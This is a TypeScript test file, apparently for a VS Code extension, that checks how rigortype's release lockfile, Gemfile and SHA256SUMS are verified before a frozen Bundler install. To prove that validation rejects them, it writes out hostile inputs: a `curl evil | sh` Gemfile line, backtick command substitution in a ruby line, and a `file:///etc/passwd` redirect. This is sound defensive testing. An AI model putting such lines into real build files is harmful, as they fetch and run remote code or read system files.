// The release lockfile (#2754): what the managed install fetches for a
// version, how it checks the files, and what it installs from when they are
// missing or do not verify. The fixture is what `tool/release_lockfile.rb
// lock` wrote for rigortype 0.4.9 (on a macOS machine, so PLATFORMS also
// lists that machine's own platform); spec/tool/release_lockfile_spec.rb
// holds the Ruby side to the same files.

import assert from "node:assert/strict";
import * as crypto from "node:crypto";
import * as fs from "node:fs";
import * as http from "node:http";
import type { AddressInfo } from "node:net";
import * as path from "node:path";
import { afterEach, beforeEach, describe, it } from "node:test";

import {
  Fetch,
  Fetched,
  RELEASE_DOWNLOAD_BASE,
  download,
  fetchReleaseLock,
  gemfileProblems,
  lockfileProblems,
  redirectTarget,
  releaseAssetNames,
  sumsProblems,
} from "../src/releaseLock";
import {
  bundleEnv,
  classifyBuildFailure,
  initRuntime,
  installManagedResult,
  setReleaseLockFetch,
  stageInstall,
} from "../src/runtime";
import { ExtensionMode, stub } from "./vscode-stub";
import { Sandbox, fakeContext, fakeOutput, sandbox, script, write } from "./helpers";

const VERSION = "0.4.9";
const FIXTURES = path.resolve(__dirname, "..", "..", "test", "fixtures", "release-lock");
const names = releaseAssetNames(VERSION);
const fixture = (name: string): Buffer => fs.readFileSync(path.join(FIXTURES, name));

/** The three release files, each replaceable; SHA256SUMS recomputed unless `sums` is given. */
function release(overrides: { gemfile?: string; lockfile?: string; sums?: string } = {}) {
  const gemfile = overrides.gemfile === undefined ? fixture(names.gemfile) : Buffer.from(overrides.gemfile);
  const lockfile = overrides.lockfile === undefined ? fixture(names.lockfile) : Buffer.from(overrides.lockfile);
  const digest = (b: Buffer) => crypto.createHash("sha256").update(b).digest("hex");
  const sums =
    overrides.sums === undefined
      ? Buffer.from(`${digest(gemfile)}  ${names.gemfile}\n${digest(lockfile)}  ${names.lockfile}\n`)
      : Buffer.from(overrides.sums);
  return { [names.gemfile]: gemfile, [names.lockfile]: lockfile, [names.sums]: sums };
}

/** A fake download that serves `files` under the version's release URL and records every URL asked for. */
function serve(files: Record<string, Buffer | Fetched>, version = VERSION): Fetch & { asked: string[] } {
  const asked: string[] = [];
  const fetch = async (url: string): Promise<Fetched> => {
    asked.push(url);
    const prefix = `${RELEASE_DOWNLOAD_BASE}/v${version}/`;
    const entry = url.startsWith(prefix) ? files[url.slice(prefix.length)] : undefined;
    if (entry === undefined) {
      return { status: "not-found" };
    }
    return Buffer.isBuffer(entry) ? { status: "ok", body: entry } : entry;
  };
  return Object.assign(fetch, { asked });
}

const lockText = (): string => fixture(names.lockfile).toString("utf8");

describe("the fixture", () => {
  it("verifies, and pins the version it is named for", async () => {
    const result = await fetchReleaseLock(VERSION, serve(release()));
    assert.equal(result.kind, "verified");
    assert.ok(lockText().includes(`DEPENDENCIES\n  rigortype (= ${VERSION})\n`));
  });

  it("is fetched from the version's GitHub release, by its asset names", async () => {
    const fetch = serve(release());
    await fetchReleaseLock(VERSION, fetch);
    assert.deepEqual(
      [...fetch.asked].sort(),
      [names.gemfile, names.lockfile, names.sums]
        .map((n) => `https://github.com/rigortype/rigor/releases/download/v${VERSION}/${n}`)
        .sort(),
    );
  });
});

describe("fetchReleaseLock: missing", () => {
  it("a release without a lockfile is missing, and nothing else is fetched", async () => {
    const fetch = serve({});
    const result = await fetchReleaseLock(VERSION, fetch);
    assert.equal(result.kind, "missing");
    assert.match((result as { reason: string }).reason, /has no rigortype-0\.4\.9\.Gemfile\.lock/);
    assert.equal(fetch.asked.length, 1);
  });

  it("an unreachable GitHub is missing, not a mismatch", async () => {
    const offline = serve({ [names.lockfile]: { status: "error", reason: "getaddrinfo ENOTFOUND github.com" } });
    const result = await fetchReleaseLock(VERSION, offline);
    assert.deepEqual(result.kind, "missing");
    assert.match((result as { reason: string }).reason, /ENOTFOUND/);
  });

  it("a SHA256SUMS that fails to download after the lockfile did is missing", async () => {
    const files = { ...release(), [names.sums]: { status: "error", reason: "timed out" } as Fetched };
    assert.equal((await fetchReleaseLock(VERSION, serve(files))).kind, "missing");
  });
});

describe("fetchReleaseLock: mismatch", () => {
  const mismatch = async (files: Record<string, Buffer | Fetched>, pattern: RegExp, version = VERSION) => {
    const result = await fetchReleaseLock(version, serve(files, version));
    assert.equal(result.kind, "mismatch");
    assert.match((result as { reason: string }).reason, pattern);
  };

  it("a lockfile that pins another rigortype version", async () => {
    // The 0.4.9 files, published as 0.5.0's.
    const other = releaseAssetNames("0.5.0");
    const files = release();
    const digest = (b: Buffer) => crypto.createHash("sha256").update(b).digest("hex");
    await mismatch(
      {
        [other.gemfile]: files[names.gemfile],
        [other.lockfile]: files[names.lockfile],
        [other.sums]: Buffer.from(
          `${digest(files[names.gemfile])}  ${other.gemfile}\n${digest(files[names.lockfile])}  ${other.lockfile}\n`,
        ),
      },
      /no rigortype \(0\.5\.0\) among the locked gems.*the dependencies are \["rigortype \(= 0\.4\.9\)"\]/,
      "0.5.0",
    );
  });

  it("a lockfile that does not match its SHA256", async () => {
    const files = release();
    files[names.lockfile] = Buffer.from(lockText().replace("prism (1.9.0)", "prism (1.8.0)"));
    await mismatch(files, /rigortype-0\.4\.9\.Gemfile\.lock does not match its SHA256/);
  });

  it("a SHA256SUMS that leaves a file out", async () => {
    const files = release();
    files[names.sums] = Buffer.from(files[names.sums].toString("utf8").split("\n")[1] + "\n");
    await mismatch(files, /rigortype-0\.4\.9\.Gemfile is not listed/);
  });

  it("a release with the lockfile but no SHA256SUMS, or no Gemfile", async () => {
    const files = release();
    await mismatch({ ...files, [names.sums]: { status: "not-found" } }, /has .*Gemfile\.lock but no rigortype-0\.4\.9\.SHA256SUMS/);
    await mismatch({ ...files, [names.gemfile]: { status: "not-found" } }, /but no rigortype-0\.4\.9\.Gemfile$/);
  });

  it("a Gemfile with any other line, even with a matching SHA256", async () => {
    const gemfile = `${fixture(names.gemfile).toString("utf8")}system("curl evil | sh")\n`;
    await mismatch(release({ gemfile }), /unexpected line "system/);
  });
});

describe("gemfileProblems", () => {
  const gemfile = (lines: string[]) => `${lines.join("\n")}\n`;
  const SOURCE = 'source "https://rubygems.org"';
  const GEM = `gem "rigortype", "= ${VERSION}"`;

  it("accepts the three lines, with or without the ruby line, and comments", () => {
    assert.deepEqual(gemfileProblems(gemfile(["# a comment", SOURCE, 'ruby ">= 4.0.0", "< 4.1"', GEM]), VERSION), []);
    assert.deepEqual(gemfileProblems(gemfile([SOURCE, GEM]), VERSION), []);
  });

  it("refuses another version, another source, or a missing line", () => {
    assert.match(gemfileProblems(gemfile([SOURCE, 'gem "rigortype", "= 0.4.8"']), VERSION).join(), /unexpected line.*no `gem/);
    assert.match(gemfileProblems(gemfile(['source "https://gems.example"', GEM]), VERSION).join(), /unexpected line.*no `source/);
    assert.match(gemfileProblems(gemfile([GEM]), VERSION).join(), /no `source/);
  });

  it("refuses a ruby line that is not quoted requirements", () => {
    for (const line of ["ruby RUBY_VERSION", 'ruby "#{`id`}"', 'ruby ">= 4.0.0" if system("x")', "ruby "]) {
      assert.match(gemfileProblems(gemfile([SOURCE, line, GEM]), VERSION).join(), /unexpected line/, line);
    }
  });

  it("refuses a repeated line", () => {
    assert.match(gemfileProblems(gemfile([SOURCE, GEM, GEM]), VERSION).join(), /more than one gem line/);
  });
});

describe("lockfileProblems", () => {
  const edit = (from: string | RegExp, to: string): string => {
    const text = lockText();
    const edited = text.replace(from, to);
    assert.notEqual(edited, text, `the fixture holds ${String(from)}`);
    return edited;
  };

  it("accepts the fixture", () => {
    assert.deepEqual(lockfileProblems(lockText(), VERSION), []);
  });

  it("refuses a second dependency, or a range instead of the exact version", () => {
    assert.match(
      lockfileProblems(edit("  rigortype (= 0.4.9)\n", "  rigortype (= 0.4.9)\n  extra\n"), VERSION).join(),
      /the dependencies are/,
    );
    assert.match(lockfileProblems(edit("  rigortype (= 0.4.9)\n", "  rigortype (~> 0.4)\n"), VERSION).join(), /the dependencies are/);
  });

  it("refuses another source", () => {
    assert.match(
      lockfileProblems(`GIT\n  remote: https://example.com/x.git\n  specs:\n    x (1)\n\n${lockText()}`, VERSION).join(),
      /a GIT source/,
    );
    assert.match(
      lockfileProblems(edit("  remote: https://rubygems.org/\n", "  remote: https://gems.example/\n"), VERSION).join(),
      /the remotes are/,
    );
    // A second remote beside rubygems.org, as a source with two remotes is written.
    assert.match(
      lockfileProblems(edit("  remote: https://rubygems.org/\n", "  remote: https://rubygems.org/\n  remote: https://gems.example/\n"), VERSION).join(),
      /the remotes are \["https:\/\/rubygems\.org\/","https:\/\/gems\.example\/"\]/,
    );
    for (const section of ["PATH", "PLUGIN SOURCE"]) {
      const text = `${section}\n  remote: ../x\n  specs:\n    x (1)\n\n${lockText()}`;
      assert.match(lockfileProblems(text, VERSION).join(), new RegExp(`a ${section} source`), section);
    }
  });

  it("refuses a gem without a SHA256 checksum, or no CHECKSUMS at all", () => {
    assert.match(lockfileProblems(edit(/^  prism \(1\.9\.0\) sha256=.*\n/m, ""), VERSION).join(), /no SHA256 checksum for prism \(1\.9\.0\)/);
    assert.match(lockfileProblems(edit(/sha256=7b530c/, "sha512=7b530c"), VERSION).join(), /no SHA256 checksum for prism/);
    assert.match(lockfileProblems(edit(/sha256=7b530c[0-9a-f]+/, "sha256=7b530c"), VERSION).join(), /no SHA256 checksum for prism/);
    assert.match(lockfileProblems(edit(/CHECKSUMS\n(  .*\n)+/, ""), VERSION).join(), /no CHECKSUMS section/);
  });

  it("refuses a repeated section, or text before the first", () => {
    assert.match(lockfileProblems(`${lockText()}\nDEPENDENCIES\n  other\n`, VERSION).join(), /not a lockfile/);
    assert.match(lockfileProblems(`  stray\n${lockText()}`, VERSION).join(), /not a lockfile/);
  });
});

describe("sumsProblems", () => {
  it("accepts sha256sum's binary marker too", () => {
    const body = Buffer.from("x");
    const digest = crypto.createHash("sha256").update(body).digest("hex");
    assert.deepEqual(sumsProblems(`${digest} *f\n`, { f: body }), []);
    assert.match(sumsProblems(`${digest}  f\n`, { f: Buffer.from("y") }).join(), /f does not match its SHA256/);
  });
});

describe("stageInstall", () => {
  let sb: Sandbox;

  beforeEach(() => {
    stub.reset();
    sb = sandbox();
    initRuntime(fakeContext(path.join(sb.dir, "storage"), ExtensionMode.Production));
  });

  afterEach(() => {
    delete process.env.RIGOR_VSCODE_RUNTIME_GEM_PATH;
    sb.dispose();
  });

  const staging = (): string => path.join(sb.dir, "staging");
  const read = (name: string): string | undefined => {
    const file = path.join(staging(), name);
    return fs.existsSync(file) ? fs.readFileSync(file, "utf8") : undefined;
  };

  it("writes the release's Gemfile and lockfile, byte for byte, and installs frozen", async () => {
    const output = fakeOutput();
    const frozen = await stageInstall(staging(), VERSION, output as never, serve(release()));
    assert.equal(frozen, true);
    assert.equal(read("Gemfile"), fixture(names.gemfile).toString("utf8"));
    assert.equal(read("Gemfile.lock"), lockText());
    assert.match(output.lines.join("\n"), /from the lockfile its release published, frozen/);
    assert.deepEqual(stub.warnings(), []);
  });

  it("without a release lockfile: the one-line Gemfile, no lockfile, unfrozen, and the log says so", async () => {
    const output = fakeOutput();
    const frozen = await stageInstall(staging(), "0.4.7", output as never, serve({}, "0.4.7"));
    assert.equal(frozen, false);
    assert.equal(read("Gemfile"), "source 'https://rubygems.org'\ngem 'rigortype', '= 0.4.7'\n");
    assert.equal(read("Gemfile.lock"), undefined);
    assert.match(output.lines.join("\n"), /no release lockfile .*: resolving rigortype 0\.4\.7's dependencies now, so this install is not reproducible/);
    assert.deepEqual(stub.warnings(), []);
  });

  it("a release lockfile that does not verify is not used, and the user is told", async () => {
    const output = fakeOutput();
    const files = release();
    files[names.lockfile] = Buffer.from(lockText().replace("prism (1.9.0)", "prism (1.8.0)"));
    const frozen = await stageInstall(staging(), VERSION, output as never, serve(files));
    assert.equal(frozen, false);
    assert.equal(read("Gemfile.lock"), undefined);
    assert.equal(read("Gemfile"), `source 'https://rubygems.org'\ngem 'rigortype', '= ${VERSION}'\n`);
    assert.match(output.lines.join("\n"), /the release lockfile did not verify .*not reproducible/);
    assert.match(stub.warnings().join(), /did not verify .*does not match its SHA256/);
  });

  it("the development override installs from its checkout and fetches nothing", async () => {
    process.env.RIGOR_VSCODE_RUNTIME_GEM_PATH = "/src/rigor";
    initRuntime(fakeContext(path.join(sb.dir, "storage"), ExtensionMode.Development));
    const fetch = serve(release());
    assert.equal(await stageInstall(staging(), "dev", fakeOutput() as never, fetch), false);
    assert.equal(read("Gemfile"), "source 'https://rubygems.org'\ngem 'rigortype', path: '/src/rigor'\n");
    assert.deepEqual(fetch.asked, []);
  });
});

describe("installing from a release lockfile", () => {
  let sb: Sandbox;
  const storage = (): string => path.join(sb.dir, "storage");
  const bundleLog = (): string => path.join(sb.dir, "bundle.log");
  const mismatchMarker = (): string => path.join(sb.dir, "checksums-mismatch");
  const failMarker = (): string => path.join(sb.dir, "install-fails");

  /**
   * A Ruby that answers the probe and acts as its own Bundler: `install`
   * logs its environment and fails frozen on a lockfile that pins
   * `tsort (0.2.99)`, which rubygems.org does not serve; while a marker
   * file exists, it fails every install with Bundler's checksum refusal or
   * with a network error;
   * `exec` prints `rigor 0.4.9`.
   */
  function fakeRuby(): void {
    const ruby = path.join(sb.bin, "ruby");
    write(`${ruby}.bundle`);
    script(
      ruby,
      [
        `case "$1" in -e) printf '4.0.5\\ntrue\\n${ruby}\\n${ruby}.bundle\\nfalse\\ntrue'; exit 0;; esac`,
        'case "$2" in',
        "  install)",
        `    echo "frozen=\${BUNDLE_FROZEN:-} gemfile=$(cat "$BUNDLE_GEMFILE")" >> "${bundleLog()}"`,
        `    if [ -f "${mismatchMarker()}" ]; then echo "Bundler found mismatched checksums. This is a potential security risk."; exit 37; fi`,
        `    if [ -f "${failMarker()}" ]; then echo "Could not fetch specs from https://rubygems.org/"; exit 17; fi`,
        '    case "$(cat "$BUNDLE_GEMFILE.lock" 2>/dev/null)" in',
        '      *"tsort (0.2.99)"*) if [ "$BUNDLE_FROZEN" = true ]; then echo "Could not find tsort-0.2.99 in rubygems repository https://rubygems.org/"; exit 7; fi;;',
        "    esac",
        "    exit 0;;",
        '  exec) echo "rigor 0.4.9"; exit 0;;',
        "esac",
        "exit 1",
      ].join("\n"),
    );
  }

  /** An output channel that also takes `append`, which `bundle install`'s streamed output uses. */
  const channel = () => Object.assign(fakeOutput(), { append() {}, show() {} });

  const attempts = (): string[] =>
    fs.existsSync(bundleLog())
      ? fs.readFileSync(bundleLog(), "utf8").split("\n").filter((l) => l.startsWith("frozen="))
      : [];

  beforeEach(() => {
    stub.reset();
    sb = sandbox();
    initRuntime(fakeContext(storage(), ExtensionMode.Production));
    fakeRuby();
  });

  afterEach(() => {
    setReleaseLockFetch(undefined);
    sb.dispose();
  });

  it("a locked gem rubygems.org does not serve: the frozen install fails, and it installs unlocked instead", async () => {
    // The review's case: tsort moved to a version that does not exist, checksums recomputed, so every check passes.
    const lockfile = lockText().replace(/tsort \(0\.2\.0\)/g, "tsort (0.2.99)");
    setReleaseLockFetch(serve(release({ lockfile })));
    const output = channel();
    assert.equal(await installManagedResult(output as never, { version: VERSION }), "installed");
    const tried = attempts();
    assert.equal(tried.length, 2, tried.join("\n"));
    assert.match(tried[0], /^frozen=true gemfile=# rigortype 0\.4\.9/);
    assert.match(tried[1], /^frozen= gemfile=source 'https:\/\/rubygems\.org'/);
    const dir = path.join(storage(), "runtime", VERSION);
    assert.equal(fs.readFileSync(path.join(dir, "Gemfile"), "utf8"), `source 'https://rubygems.org'\ngem 'rigortype', '= ${VERSION}'\n`);
    assert.equal(fs.existsSync(path.join(dir, "Gemfile.lock")), false);
    assert.match(stub.warnings().join(), /did not install from the lockfile its release published/);
    assert.match(output.lines.join("\n"), /the frozen install from the release lockfile failed: .*not reproducible/);
  });

  it("a checksum mismatch fails closed: no unlocked retry, and the hint names it", async () => {
    write(mismatchMarker());
    setReleaseLockFetch(serve(release()));
    assert.equal(await installManagedResult(channel() as never, { version: VERSION }), "failed");
    assert.deepEqual(attempts().map((l) => l.split(" ")[0]), ["frozen=true"]);
    assert.equal(fs.existsSync(path.join(storage(), "runtime", VERSION)), false);
    assert.match(stub.messages.map((m) => m.text).join(), /checksum differs from the one the release lockfile records/);
  });

  it("an unlocked install that fails is not tried twice", async () => {
    write(failMarker());
    setReleaseLockFetch(serve({}));
    assert.equal(await installManagedResult(channel() as never, { version: VERSION }), "failed");
    assert.deepEqual(attempts().map((l) => l.split(" ")[0]), ["frozen="]);
    assert.deepEqual(stub.warnings(), []);
  });

  it("a release lockfile that installs is installed frozen, once", async () => {
    setReleaseLockFetch(serve(release()));
    assert.equal(await installManagedResult(channel() as never, { version: VERSION }), "installed");
    assert.deepEqual(attempts().map((l) => l.split(" ")[0]), ["frozen=true"]);
    assert.equal(fs.readFileSync(path.join(storage(), "runtime", VERSION, "Gemfile.lock"), "utf8"), lockText());
    assert.deepEqual(stub.warnings(), []);
  });
});

describe("bundleEnv", () => {
  it("installs a release lockfile frozen, and every mode keeps the Bundler it runs", () => {
    const dir = "/storage/runtime/0.4.9";
    assert.equal(bundleEnv(dir, "install-frozen").BUNDLE_FROZEN, "true");
    assert.equal(bundleEnv(dir, "install").BUNDLE_FROZEN, undefined);
    assert.equal(bundleEnv(dir, "exec").BUNDLE_FROZEN, "true");
    for (const mode of ["install", "install-frozen", "exec"] as const) {
      assert.equal(bundleEnv(dir, mode).BUNDLE_VERSION, "system", mode);
    }
  });
});

describe("classifyBuildFailure: checksum", () => {
  it("Bundler refusing a gem whose checksum differs from the lockfile's", () => {
    assert.equal(
      classifyBuildFailure("Bundler found mismatched checksums. This is a potential security risk.\n  tsort (0.2.0) sha256=0000"),
      "checksum",
    );
  });
});

describe("download", () => {
  let server: http.Server;
  let base: string;
  const routes = new Map<string, (res: http.ServerResponse) => void>();

  beforeEach(async () => {
    routes.clear();
    server = http.createServer((req, res) => {
      const route = routes.get(req.url ?? "");
      if (route) {
        route(res);
      } else {
        res.writeHead(404).end();
      }
    });
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });

  it("follows a redirect, as a release asset's does, and returns the bytes", async () => {
    routes.set("/asset", (res) => res.writeHead(302, { location: "/storage/asset" }).end());
    routes.set("/storage/asset", (res) => res.writeHead(200).end("lock"));
    const got = await download(`${base}/asset`);
    assert.equal(got.status, "ok");
    assert.equal((got as { body: Buffer }).body.toString(), "lock");
  });

  it("a 404 is not-found; another status is an error", async () => {
    assert.deepEqual(await download(`${base}/nothing`), { status: "not-found" });
    routes.set("/down", (res) => res.writeHead(503).end());
    assert.match((await download(`${base}/down`) as { reason: string }).reason, /answered 503/);
  });

  it("gives up after five redirects, and on a body over the limit", async () => {
    routes.set("/loop", (res) => res.writeHead(302, { location: "/loop" }).end());
    assert.match((await download(`${base}/loop`) as { reason: string }).reason, /redirected too many times/);
    routes.set("/big", (res) => res.writeHead(200).end("x".repeat(64)));
    assert.match((await download(`${base}/big`, { maxBytes: 16 }) as { reason: string }).reason, /larger than 16 bytes/);
  });

  it("names the URL asked for, not the storage URL it redirected to", async () => {
    routes.set("/asset", (res) => res.writeHead(302, { location: "/signed?sig=secret" }).end());
    routes.set("/signed?sig=secret", (res) => res.writeHead(500).end());
    assert.equal((await download(`${base}/asset`) as { reason: string }).reason, `${base}/asset answered 500`);
  });

  it("a connection that fails is an error", async () => {
    const closed = base;
    await new Promise<void>((resolve) => server.close(() => resolve()));
    server = http.createServer();
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    assert.equal((await download(`${closed}/asset`)).status, "error");
  });
});

describe("redirectTarget", () => {
  it("resolves a relative location, and never leaves HTTPS", () => {
    assert.equal(redirectTarget("https://github.com/a/b", "/c"), "https://github.com/c");
    assert.equal(
      redirectTarget("https://github.com/a", "https://release-assets.githubusercontent.com/x"),
      "https://release-assets.githubusercontent.com/x",
    );
    assert.equal(redirectTarget("https://github.com/a", "http://github.com/a"), undefined);
    assert.equal(redirectTarget("https://github.com/a", "file:///etc/passwd"), undefined);
  });
});
